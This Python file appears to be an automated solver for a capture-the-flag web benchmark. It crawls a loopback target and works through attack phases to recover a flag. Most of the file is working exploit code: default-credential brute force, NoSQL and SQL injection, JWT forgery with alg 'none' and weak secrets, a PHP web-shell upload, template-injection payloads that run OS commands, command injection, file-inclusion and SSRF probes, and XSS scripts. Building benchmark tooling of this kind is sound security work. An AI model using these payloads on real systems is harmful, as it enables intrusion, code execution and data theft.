#!/usr/bin/env python3
"""Deterministic black-box executor for the XBEN frozen subset.

Protocol (see ../README.md): invoked by runner/run_one.py with BENCH_URL
(loopback only), BENCH_DESCRIPTION and BENCH_TIER=A in the environment.
Prints ONLY the recovered flag to stdout (captured by the parent, never
logged); all progress goes to stderr without response bodies or flags.
Exit 0 = flag printed, 1 = honestly unsolved, 2 = bad invocation/scope.

Design constraints:
- Stdlib only, no model API, no secrets, no subprocess, no filesystem reads
  beyond this file: the only way to learn the flag is over HTTP from the
  target. BENCH_ID is deliberately ignored (no per-challenge solutions,
  no memorised answers); FLAG/flag env vars are dropped unread.
- Scope is enforced in code: BENCH_URL must be http(s) on a loopback host,
  redirects/requests never leave that exact origin.
- Bounded: internal deadline (default 25 min, hard cap 29) and a request
  cap, both below the parent's 30-minute kill.
"""
import base64
import hashlib
import hmac
import http.cookiejar
import json
import os
import re
import secrets
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from html.parser import HTMLParser

LOOPBACK_HOSTS = {"127.0.0.1", "localhost", "::1"}
FLAG_UUID_RE = re.compile(
    r"flag\{[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-"
    r"[0-9a-fA-F]{4}-[0-9a-fA-F]{12}\}")
FLAG_RE = re.compile(r"flag\{[A-Za-z0-9_!.\-]{4,200}\}")
PLACEHOLDERS = {"example", "test", "xxxx", "your_flag", "flag_here", "uuid",
                "placeholder", "redacted", "example_flag"}


def find_flag(text):
    """Return a plausible flag from response text, or None.

    The harness injects flag{<uuid4>}, so UUID-shaped matches win; generic
    matches are a fallback with obvious placeholders rejected.
    """
    if not text:
        return None
    m = FLAG_UUID_RE.search(text)
    if m:
        return m.group(0)
    for m in FLAG_RE.finditer(text):
        inner = m.group(0)[5:-1].lower()
        if inner not in PLACEHOLDERS and "..." not in inner and "*" not in inner:
            return m.group(0)
    return None


class Found(Exception):
    def __init__(self, flag):
        self.flag = flag


class Budget(Exception):
    pass


def log(msg):
    print(f"[executor] {msg}", file=sys.stderr, flush=True)


class _Redirect(urllib.request.HTTPRedirectHandler):
    """Follow redirects only within the original loopback origin."""

    def __init__(self, origin):
        self.origin = origin

    def redirect_request(self, req, fp, code, msg, headers, newurl):
        p = urllib.parse.urlsplit(newurl)
        if (p.scheme, p.hostname, p.port) != self.origin:
            return None  # surfaces as HTTPError; body still scanned
        return super().redirect_request(req, fp, code, msg, headers, newurl)


class Session:
    def __init__(self, client, name):
        self.client = client
        self.name = name
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar),
            _Redirect(client.origin))

    def cookies(self):
        return {c.name: c.value for c in self.jar}

    def request(self, method, url, data=None, json_body=None, headers=None,
                raw=None, content_type=None):
        c = self.client
        c.check_budget()
        p = urllib.parse.urlsplit(url)
        if (p.scheme, p.hostname, p.port) != c.origin:
            raise ValueError(f"out-of-scope URL refused: {p.hostname}")
        body, hdrs = raw, {"User-Agent": "xben-executor/1.0",
                           "Accept": "text/html,application/json,*/*"}
        if json_body is not None:
            body = json.dumps(json_body).encode()
            hdrs["Content-Type"] = "application/json"
        elif data is not None:
            body = urllib.parse.urlencode(data, doseq=True).encode()
            hdrs["Content-Type"] = "application/x-www-form-urlencoded"
        if content_type:
            hdrs["Content-Type"] = content_type
        if headers:
            hdrs.update(headers)
        req = urllib.request.Request(url, data=body, headers=hdrs,
                                     method=method)
        c.requests += 1
        try:
            with self.opener.open(req, timeout=c.timeout) as resp:
                text = resp.read(2_000_000).decode("utf-8", "replace")
                status, final = resp.status, resp.geturl()
                resp_headers = dict(resp.headers.items())
        except urllib.error.HTTPError as e:
            text = e.read(2_000_000).decode("utf-8", "replace")
            status, final = e.code, e.geturl()
            resp_headers = dict(e.headers.items()) if e.headers else {}
        except (urllib.error.URLError, ConnectionError, TimeoutError, OSError):
            return 0, url, "", {}
        flag = find_flag(text) or find_flag(json.dumps(resp_headers))
        if not flag:  # e.g. php://filter base64-encode LFI responses
            for blob in re.findall(r"[A-Za-z0-9+/=]{24,}", text or ""):
                try:
                    decoded = base64.b64decode(
                        blob + "=" * (-len(blob) % 4)).decode("utf-8", "ignore")
                except Exception:
                    continue
                flag = find_flag(decoded)
                if flag:
                    break
        if not flag:
            flag = find_flag(";".join(f"{k}={v}"
                                      for k, v in self.cookies().items()))
        if flag:
            raise Found(flag)
        return status, final, text, resp_headers


class PageParser(HTMLParser):
    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.links, self.forms = [], []
        self._form = None

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == "a" and a.get("href"):
            self.links.append(a["href"])
        elif tag == "form":
            self._form = {"action": a.get("action", ""), "method":
                          (a.get("method") or "get").lower(),
                          "enctype": a.get("enctype", ""), "fields": []}
            self.forms.append(self._form)
        elif tag in ("input", "textarea", "select") and self._form is not None:
            if a.get("name"):
                self._form["fields"].append(
                    {"name": a["name"],
                     "type": (a.get("type") or "text").lower(),
                     "value": a.get("value", "")})

    def handle_endtag(self, tag):
        if tag == "form":
            self._form = None


COMMON_PATHS = [
    "/", "/robots.txt", "/flag", "/flag.txt", "/api/flag", "/admin",
    "/admin/", "/admin/flag", "/dashboard", "/login", "/register",
    "/signup", "/signin", "/profile", "/account", "/settings", "/users",
    "/user", "/api/users", "/api/user", "/api/me", "/me", "/search",
    "/graphql", "/api/graphql", "/upload", "/files", "/download",
    "/.env", "/secret", "/private", "/debug", "/console", "/home",
    "/index.php", "/admin.php", "/login.php", "/register.php",
    "/dashboard.php", "/profile.php", "/search.php", "/upload.php",
    "/api/docs", "/swagger", "/openapi.json", "/.git/HEAD",
]
DEFAULT_CREDS = [
    ("admin", "admin"), ("admin", "password"), ("admin", "admin123"),
    ("admin", "123456"), ("administrator", "administrator"),
    ("administrator", "password"), ("test", "test"), ("guest", "guest"),
    ("user", "user"), ("demo", "demo"), ("root", "root"),
    ("admin", "letmein"), ("admin", "changeme"), ("admin", "secret"),
]
FLAG_PATHS = ["/flag", "/flag.txt", "/app/flag", "/app/flag.txt", "flag",
              "flag.txt", "../flag", "../flag.txt", "../../flag.txt"]
CAT = "cat /flag /flag.txt /app/flag* ./flag* ../flag* 2>/dev/null"


class Client:
    def __init__(self, base, budget_seconds, max_requests):
        p = urllib.parse.urlsplit(base)
        if p.scheme not in ("http", "https") or p.hostname not in LOOPBACK_HOSTS:
            raise ValueError("BENCH_URL must be http(s) on a loopback host")
        self.base = base if base.endswith("/") else base + "/"
        self.origin = (p.scheme, p.hostname, p.port)
        self.deadline = time.monotonic() + budget_seconds
        self.max_requests = max_requests
        self.requests = 0
        self.timeout = 8
        self.sessions = {}
        self.forms = []          # (page_url, form)
        self.links = set()
        self.visited = set()
        self.username = "u" + secrets.token_hex(4)
        self.password = "Pw!" + secrets.token_hex(6)

    def check_budget(self):
        if time.monotonic() > self.deadline or self.requests >= self.max_requests:
            raise Budget()

    def session(self, name):
        if name not in self.sessions:
            self.sessions[name] = Session(self, name)
        return self.sessions[name]

    def url(self, path):
        return urllib.parse.urljoin(self.base, path)

    def same_origin(self, url):
        p = urllib.parse.urlsplit(url)
        return (p.scheme, p.hostname, p.port) == self.origin

    # -- discovery ------------------------------------------------------
    def absorb(self, page_url, text):
        parser = PageParser()
        try:
            parser.feed(text or "")
        except Exception:
            return []
        new_links = []
        for href in parser.links:
            u = urllib.parse.urljoin(page_url, href)
            u = urllib.parse.urldefrag(u)[0]
            if self.same_origin(u) and u not in self.links:
                self.links.add(u)
                new_links.append(u)
        for form in parser.forms:
            key = (urllib.parse.urljoin(page_url, form["action"]),
                   form["method"],
                   tuple(f["name"] for f in form["fields"]))
            if not any((urllib.parse.urljoin(pu, f["action"]), f["method"],
                        tuple(x["name"] for x in f["fields"])) == key
                       for pu, f in self.forms):
                self.forms.append((page_url, form))
        return new_links

    def get(self, sess, url, **kw):
        status, final, text, _ = sess.request("GET", url, **kw)
        if text:
            self.absorb(final, text)
        return status, final, text

    def crawl(self, sess, seeds, max_pages=60):
        queue = [self.url(s) if s.startswith("/") else s for s in seeds]
        seen = 0
        while queue and seen < max_pages:
            url = queue.pop(0)
            key = (sess.name, url)
            if key in self.visited or not self.same_origin(url):
                continue
            self.visited.add(key)
            seen += 1
            status, final, text = self.get(sess, url)
            if status and text:
                for link in self.absorb(final, text):
                    if link not in queue:
                        queue.append(link)

    # -- forms ----------------------------------------------------------
    def fill(self, form, overrides=None):
        data = {}
        for f in form["fields"]:
            name, low = f["name"], f["name"].lower()
            if f["type"] in ("submit", "button", "image", "file"):
                continue
            if f["type"] == "hidden" or f["value"]:
                data[name] = f["value"]
            elif "pass" in low:
                data[name] = self.password
            elif "mail" in low:
                data[name] = f"{self.username}@example.invalid"
            elif any(k in low for k in ("user", "login", "name", "account")):
                data[name] = self.username
            elif f["type"] == "number":
                data[name] = "1"
            elif f["type"] == "checkbox":
                data[name] = "on"
            else:
                data[name] = "test"
        if overrides:
            data.update(overrides)
        return data

    def submit(self, sess, page_url, form, overrides=None):
        action = urllib.parse.urljoin(page_url, form["action"] or page_url)
        if not self.same_origin(action):
            return 0, action, ""
        data = self.fill(form, overrides)
        if form["method"] == "post":
            status, final, text, _ = sess.request("POST", action, data=data)
        else:
            sep = "&" if "?" in action else "?"
            status, final, text, _ = sess.request(
                "GET", action + sep + urllib.parse.urlencode(data))
        if text:
            self.absorb(final, text)
        return status, final, text

    def auth_forms(self, kind):
        out = []
        for page, form in self.forms:
            action = urllib.parse.urljoin(page, form["action"] or page).lower()
            names = " ".join(f["name"].lower() for f in form["fields"])
            has_pw = any(f["type"] == "password" for f in form["fields"])
            if not has_pw:
                continue
            if kind == "register" and any(
                    k in action for k in ("register", "signup", "sign-up",
                                          "create")):
                out.append((page, form))
            if kind == "login" and not any(
                    k in action for k in ("register", "signup", "sign-up")):
                out.append((page, form))
            _ = names
        return out

    @staticmethod
    def looks_logged_in(status, final, text):
        low = (text or "").lower()
        if any(k in low for k in ("logout", "log out", "sign out",
                                  "dashboard", "welcome", "my profile",
                                  "admin panel")):
            return True
        return bool(status in (200, 302) and
                    any(k in final.lower() for k in
                        ("dashboard", "admin", "profile", "home", "account")))

    def phase_auth(self):
        log("phase: auth (register + default credentials)")
        # Register a fresh account if offered, then use it.
        for page, form in self.auth_forms("register")[:3]:
            sess = self.session("registered")
            status, final, text = self.submit(sess, page, form)
            if self.looks_logged_in(status, final, text):
                self.crawl(sess, COMMON_PATHS, max_pages=40)
            else:  # maybe registration worked but needs a login
                for lp, lf in self.auth_forms("login")[:2]:
                    s2, f2, t2 = self.submit(sess, lp, lf)
                    if self.looks_logged_in(s2, f2, t2):
                        self.crawl(sess, COMMON_PATHS, max_pages=40)
                        break
        # Default credentials, one fresh session per attempt.
        for page, form in self.auth_forms("login")[:3]:
            user_field = next((f["name"] for f in form["fields"]
                               if f["type"] != "password"
                               and f["type"] not in ("hidden", "submit")),
                              None)
            pw_field = next((f["name"] for f in form["fields"]
                             if f["type"] == "password"), None)
            if not user_field or not pw_field:
                continue
            for i, (user, pw) in enumerate(DEFAULT_CREDS):
                sess = self.session(f"default-{i}")
                status, final, text = self.submit(
                    sess, page, form, {user_field: user, pw_field: pw})
                if self.looks_logged_in(status, final, text):
                    log(f"default credentials accepted for user {user!r}")
                    self.crawl(sess, COMMON_PATHS, max_pages=50)
                    return
        # JSON login endpoints: default creds + NoSQL operator injection.
        for path in ("/login", "/api/login", "/auth/login", "/api/auth/login"):
            for user, pw in DEFAULT_CREDS[:6]:
                self.session("json").request(
                    "POST", self.url(path),
                    json_body={"username": user, "password": pw})
            for payload in ({"username": {"$ne": None},
                             "password": {"$ne": None}},
                            {"username": "admin",
                             "password": {"$ne": None}},
                            {"username": {"$gt": ""},
                             "password": {"$gt": ""}}):
                sess = self.session("nosqli")
                status, final, text, _ = sess.request(
                    "POST", self.url(path), json_body=payload)
                if self.looks_logged_in(status, final, text) or \
                        '"token"' in (text or ""):
                    self.crawl(sess, COMMON_PATHS, max_pages=40)
                    return

    # -- injection points -------------------------------------------------
    def points(self):
        """[(method, url, params, field)] from forms and query links."""
        out, seen = [], set()
        for page, form in self.forms:
            action = urllib.parse.urljoin(page, form["action"] or page)
            if not self.same_origin(action):
                continue
            base = self.fill(form)
            for f in form["fields"]:
                if f["type"] in ("submit", "button", "image", "file",
                                 "hidden", "checkbox", "radio"):
                    continue
                key = (form["method"], urllib.parse.urlsplit(action).path,
                       f["name"])
                if key not in seen:
                    seen.add(key)
                    out.append((form["method"], action, dict(base), f["name"]))
        for link in sorted(self.links):
            p = urllib.parse.urlsplit(link)
            qs = dict(urllib.parse.parse_qsl(p.query))
            for field in qs:
                key = ("get", p.path, field)
                if key not in seen:
                    seen.add(key)
                    out.append(("get", urllib.parse.urlunsplit(
                        (p.scheme, p.netloc, p.path, "", "")), dict(qs), field))
        return out[:60]

    def send_point(self, sess, point, value):
        method, url, params, field = point
        params = dict(params, **{field: value})
        if method == "post":
            status, final, text, _ = sess.request("POST", url, data=params)
        else:
            status, final, text, _ = sess.request(
                "GET", url + "?" + urllib.parse.urlencode(params))
        if text:
            self.absorb(final, text)
        return status, final, text

    @staticmethod
    def rank(points, hints):
        def score(pt):
            field = pt[3].lower()
            path = urllib.parse.urlsplit(pt[1]).path.lower()
            return -sum(2 for h in hints if h in field) - \
                sum(1 for h in hints if h in path)
        return sorted(points, key=score)

    def probe_points(self, phase, hints, payloads, max_points=20):
        log(f"phase: {phase}")
        pts = self.rank(self.points(), hints)[:max_points]
        sessions = [self.session(n) for n in list(self.sessions)[:4]] or \
            [self.session("anon")]
        for point in pts:
            for payload in payloads:
                for sess in sessions[:2]:
                    self.send_point(sess, point, payload)

    # -- phases -----------------------------------------------------------
    def phase_idor(self):
        log("phase: idor / numeric-id enumeration")
        templates = ["/users/{i}", "/user/{i}", "/api/users/{i}",
                     "/api/user/{i}", "/profile/{i}", "/account/{i}",
                     "/posts/{i}", "/post/{i}", "/notes/{i}", "/note/{i}",
                     "/documents/{i}", "/files/{i}", "/orders/{i}"]
        for link in sorted(self.links):
            p = urllib.parse.urlsplit(link)
            if re.search(r"/\d+(/|$)", p.path):
                templates.append(re.sub(r"/\d+", "/{i}", p.path, count=1))
            qs = dict(urllib.parse.parse_qsl(p.query))
            for field, val in qs.items():
                if val.isdigit():
                    for i in range(0, 21):
                        q = dict(qs, **{field: str(i)})
                        self.get(self.session("anon"),
                                 urllib.parse.urlunsplit(
                                     (p.scheme, p.netloc, p.path,
                                      urllib.parse.urlencode(q), "")))
        sessions = [self.session(n) for n in list(self.sessions)[:3]] or \
            [self.session("anon")]
        for tmpl in dict.fromkeys(templates):
            for i in range(0, 21):
                for sess in sessions[:2]:
                    self.get(sess, self.url(tmpl.format(i=i)))

    def phase_graphql(self):
        log("phase: graphql / nosqli probes")
        queries = [
            "{__schema{queryType{fields{name}}}}",
            "{flag}", "{getFlag}", "{secret}", "{admin{flag}}",
            "{me{id username email role flag}}",
            "{users{id username email role flag}}",
            "{user(id:1){id username email role flag}}",
            "{posts{id title content flag}}",
        ]
        for path in ("/graphql", "/api/graphql", "/query", "/api/query"):
            for q in queries:
                self.session("anon").request(
                    "POST", self.url(path), json_body={"query": q})
                self.get(self.session("anon"),
                         self.url(path) + "?query=" +
                         urllib.parse.quote(q))
        # Form-style NoSQL operator injection on login-ish fields.
        for page, form in self.auth_forms("login")[:2]:
            action = urllib.parse.urljoin(page, form["action"] or page)
            for data in ({"username[$ne]": "x", "password[$ne]": "x"},
                         {"username": "admin", "password[$ne]": "x"}):
                sess = self.session("nosqli-form")
                status, final, text, _ = sess.request("POST", action,
                                                      data=data)
                if self.looks_logged_in(status, final, text):
                    self.crawl(sess, COMMON_PATHS, max_pages=40)

    def phase_jwt_and_deser(self):
        log("phase: jwt / cookie tampering")
        targets = ["/admin", "/dashboard", "/flag", "/profile", "/api/me",
                   "/api/users", "/"]
        weak = ["secret", "password", "key", "jwt", "admin", "test",
                "secretkey", "secret_key", "supersecret", "changeme",
                "123456", "default", "flask", "django", "laravel",
                "your-256-bit-secret", "s3cr3t", "private", "token"]
        seen_cookies = {}
        for sess in list(self.sessions.values()):
            seen_cookies.update(sess.cookies())
        for name, value in seen_cookies.items():
            variants = []
            parts = value.split(".")
            if len(parts) == 3:  # JWT
                try:
                    payload = json.loads(base64.urlsafe_b64decode(
                        parts[1] + "=" * (-len(parts[1]) % 4)))
                except Exception:
                    payload = {}
                if isinstance(payload, dict):
                    for changes in ({"role": "admin"}, {"isAdmin": True},
                                    {"admin": True}, {"is_admin": True},
                                    {"username": "admin"}, {"user": "admin"},
                                    {"id": 1}, {"user_id": 1}):
                        forged = dict(payload, **changes)
                        body = base64.urlsafe_b64encode(json.dumps(
                            forged, separators=(",", ":")).encode()
                        ).rstrip(b"=").decode()
                        head_none = base64.urlsafe_b64encode(json.dumps(
                            {"alg": "none", "typ": "JWT"},
                            separators=(",", ":")).encode()
                        ).rstrip(b"=").decode()
                        variants.append(f"{head_none}.{body}.")
                        for secret in weak:
                            head = base64.urlsafe_b64encode(json.dumps(
                                {"alg": "HS256", "typ": "JWT"},
                                separators=(",", ":")).encode()
                            ).rstrip(b"=").decode()
                            sig = base64.urlsafe_b64encode(hmac.new(
                                secret.encode(), f"{head}.{body}".encode(),
                                hashlib.sha256).digest()).rstrip(b"=").decode()
                            variants.append(f"{head}.{body}.{sig}")
            # Serialized-cookie role tampering (PHP/JSON/base64 blobs).
            try:
                raw = base64.b64decode(value + "=" * (-len(value) % 4),
                                       validate=False)
                text = raw.decode("utf-8", "replace")
            except Exception:
                text = ""
            if text and any(k in text for k in ("user", "role", "admin",
                                                "isAdmin", "false")):
                for old, new in (("user", "admin"), ("guest", "admin"),
                                 ("false", "true"), ("\"role\":\"user\"",
                                  "\"role\":\"admin\"")):
                    if old in text:
                        variants.append(base64.b64encode(
                            text.replace(old, new).encode()).decode())
            for variant in variants[:80]:
                sess = self.session("tamper")
                for path in targets:
                    sess.request("GET", self.url(path),
                                 headers={"Cookie": f"{name}={variant}"})

    def phase_upload(self):
        log("phase: file upload")
        shell = "<?php system($_GET['c']); ?>"
        for page, form in self.forms:
            file_fields = [f for f in form["fields"] if f["type"] == "file"]
            if not file_fields:
                continue
            action = urllib.parse.urljoin(page, form["action"] or page)
            for fname in ("shell.php", "shell.php5", "shell.phtml",
                          "shell.php.jpg"):
                boundary = "----xben" + secrets.token_hex(8)
                chunks = []
                for f in form["fields"]:
                    if f["type"] == "file":
                        chunks.append(
                            f"--{boundary}\r\nContent-Disposition: form-data; "
                            f"name=\"{f['name']}\"; filename=\"{fname}\"\r\n"
                            f"Content-Type: image/jpeg\r\n\r\n{shell}\r\n")
                    elif f["type"] not in ("submit", "button"):
                        chunks.append(
                            f"--{boundary}\r\nContent-Disposition: form-data; "
                            f"name=\"{f['name']}\"\r\n\r\n"
                            f"{self.fill(form).get(f['name'], 'test')}\r\n")
                chunks.append(f"--{boundary}--\r\n")
                sess = self.session("registered") \
                    if "registered" in self.sessions else self.session("anon")
                status, final, text, _ = sess.request(
                    "POST", action, raw="".join(chunks).encode(),
                    content_type=f"multipart/form-data; boundary={boundary}")
                self.absorb(final, text)
                for guess in (f"/uploads/{fname}", f"/upload/{fname}",
                              f"/files/{fname}", f"/{fname}"):
                    self.get(sess, self.url(guess) + "?c=" +
                             urllib.parse.quote(CAT))

    def phase_xss(self):
        log("phase: xss (stored payloads + re-crawl)")
        # No external exfiltration: payloads try to pull likely flag/admin
        # pages into the page itself, then we re-crawl in case a bot or a
        # stored rendering surfaces the result in-app.
        payloads = [
            "<script>fetch('/flag').then(r=>r.text()).then(t=>"
            "document.body.innerHTML+=t)</script>",
            "<script>fetch('/admin').then(r=>r.text()).then(t=>"
            "document.body.innerHTML+=t)</script>",
            "<img src=x onerror=\"fetch('/flag').then(r=>r.text())"
            ".then(t=>document.title=t)\">",
            "\"><svg onload=alert(1)>",
            "<script>alert(document.cookie)</script>",
        ]
        self.probe_points("xss-submit",
                          ("comment", "name", "title", "content", "bio",
                           "search", "q", "message", "post"),
                          payloads, max_points=12)
        for name in list(self.sessions)[:3]:
            self.crawl(self.session(name), COMMON_PATHS, max_pages=40)

    def run(self, description=""):
        anon = self.session("anon")
        log("phase: crawl + common paths")
        self.crawl(anon, COMMON_PATHS, max_pages=80)
        # Header-based admin bypass attempts.
        for headers in ({"X-Forwarded-For": "127.0.0.1"},
                        {"X-Real-IP": "127.0.0.1"},
                        {"X-Original-URL": "/admin"},
                        {"X-Rewrite-URL": "/admin"}):
            for path in ("/admin", "/flag", "/"):
                anon.request("GET", self.url(path), headers=headers)
        self.phase_auth()
        self.crawl(anon, sorted(self.links)[:40], max_pages=40)

        desc = (description or "").lower()
        lfi = [f"{p}{f}" for p in ("", "../", "../../", "../../../",
                                    "../../../../", "....//....//")
               for f in ("flag", "flag.txt")] + \
              ["/flag", "/flag.txt", "/etc/passwd",
               "php://filter/convert.base64-encode/resource=flag",
               "php://filter/convert.base64-encode/resource=../flag",
               "php://filter/convert.base64-encode/resource=config"]
        cmd = [f"{sep}{CAT}" for sep in ("; ", "| ", "&& ", "\n", "$(", "`")] + \
              [f"127.0.0.1; {CAT}", f"127.0.0.1 && {CAT}",
               f"test; {CAT}", f";id; {CAT}"]
        cmd = [c + (")" if c.startswith("$(") else
                    "`" if c.startswith("`") else "") for c in cmd]
        ssti = [
            "{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}",
            "{{config}}", "{{config.items()}}", "{{self}}",
            "{{''.__class__.__mro__[1].__subclasses__()}}",
            "{{config.__class__.__init__.__globals__['os'].popen('"
            + CAT + "').read()}}",
            "{{''.__class__.__mro__[1].__subclasses__()[396]('" + CAT +
            "',shell=True,stdout=-1).communicate()}}",
            "{% for x in ().__class__.__base__.__subclasses__() %}"
            "{% if 'warning' in x.__name__ %}{{x()._module.__builtins__"
            "['__import__']('os').popen('" + CAT + "').read()}}"
            "{% endif %}{% endfor %}",
            "${__import__('os').popen('" + CAT + "').read()}",
            "<%= system('" + CAT + "') %>",
            "{{_self.env.registerUndefinedFilterCallback('exec')}}"
            "{{_self.env.getFilter('" + CAT + "')}}",
            "{php}system('" + CAT + "');{/php}",
            "${\"freemarker.template.utility.Execute\"?new()('" + CAT + "')}",
            "#set($e=\"exp\")$e.getClass().forName(\"java.lang.Runtime\")"
            ".getMethod(\"exec\",$e.getClass().forName(\"java.lang.String\"))"
            ".invoke($e.getClass().forName(\"java.lang.Runtime\")"
            ".getMethod(\"getRuntime\",null).invoke(null,null),\"" + CAT + "\")",
        ]
        sqli = ["' OR '1'='1", "' OR 1=1-- ", "admin'-- ", "' OR 1=1#",
                "1 OR 1=1", "1' UNION SELECT flag FROM flags-- ",
                "' UNION SELECT flag,2,3-- ",
                "' UNION SELECT group_concat(flag) FROM flags-- ",
                "1; SELECT flag FROM flags-- "]
        ssrf = ["http://127.0.0.1/flag", "http://127.0.0.1/admin",
                "http://localhost/flag", "http://localhost/admin",
                "http://0.0.0.0/flag", "file:///flag", "file:///flag.txt",
                "file:///app/flag.txt", "http://127.0.0.1:80/flag"]

        phases = [
            ("idor", self.phase_idor),
            ("lfi/path-traversal", lambda: self.probe_points(
                "lfi/path-traversal",
                ("file", "path", "page", "template", "include", "doc",
                 "name", "load", "view"), lfi)),
            ("command-injection", lambda: self.probe_points(
                "command-injection",
                ("cmd", "command", "host", "ip", "ping", "exec", "shell",
                 "query", "input", "name", "search"), cmd)),
            ("ssti", lambda: self.probe_points(
                "ssti", ("name", "search", "q", "query", "comment", "title",
                         "content", "template", "greeting", "input"), ssti)),
            ("sqli", lambda: self.probe_points(
                "sqli", ("id", "search", "q", "query", "user", "name",
                         "category", "product"), sqli)),
            ("ssrf", lambda: self.probe_points(
                "ssrf", ("url", "uri", "redirect", "fetch", "link", "src",
                         "image", "callback", "next"), ssrf)),
            ("graphql/nosqli", self.phase_graphql),
            ("jwt/deser", self.phase_jwt_and_deser),
            ("upload", self.phase_upload),
            ("xss", self.phase_xss),
        ]
        # Description hints only reorder generic phases (tier-A text).
        hint_order = [("template", "ssti"), ("inject", "command-injection"),
                      ("file", "lfi/path-traversal"),
                      ("graphql", "graphql/nosqli"),
                      ("deserial", "jwt/deser"), ("cross-site", "xss"),
                      ("xss", "xss"), ("sql", "sqli"), ("idor", "idor"),
                      ("object", "idor"), ("credential", "idor")]
        for keyword, phase_name in hint_order:
            if keyword in desc:
                phases.sort(key=lambda p: 0 if p[0] == phase_name else 1)
                break
        for _name, fn in phases:
            fn()
            # New pages/forms may have appeared; one more crawl pass.
            self.crawl(anon, sorted(self.links)[:30], max_pages=30)
        log(f"unsolved after {self.requests} requests")


def main():
    for var in ("FLAG", "flag"):
        os.environ.pop(var, None)  # never learn the answer from the env
    base = os.environ.get("BENCH_URL", "").strip()
    if not base:
        log("BENCH_URL not set")
        return 2
    try:
        budget = min(float(os.environ.get("EXECUTOR_BUDGET_SECONDS", "1500")),
                     1740.0)
        max_requests = int(os.environ.get("EXECUTOR_MAX_REQUESTS", "6000"))
        client = Client(base, budget, max_requests)
    except (ValueError, TypeError) as exc:
        log(f"refused: {exc}")
        return 2
    try:
        client.run(os.environ.get("BENCH_DESCRIPTION", ""))
    except Found as found:
        print(found.flag)  # stdout is captured by the parent, never logged
        return 0
    except Budget:
        log("budget exhausted; unsolved")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
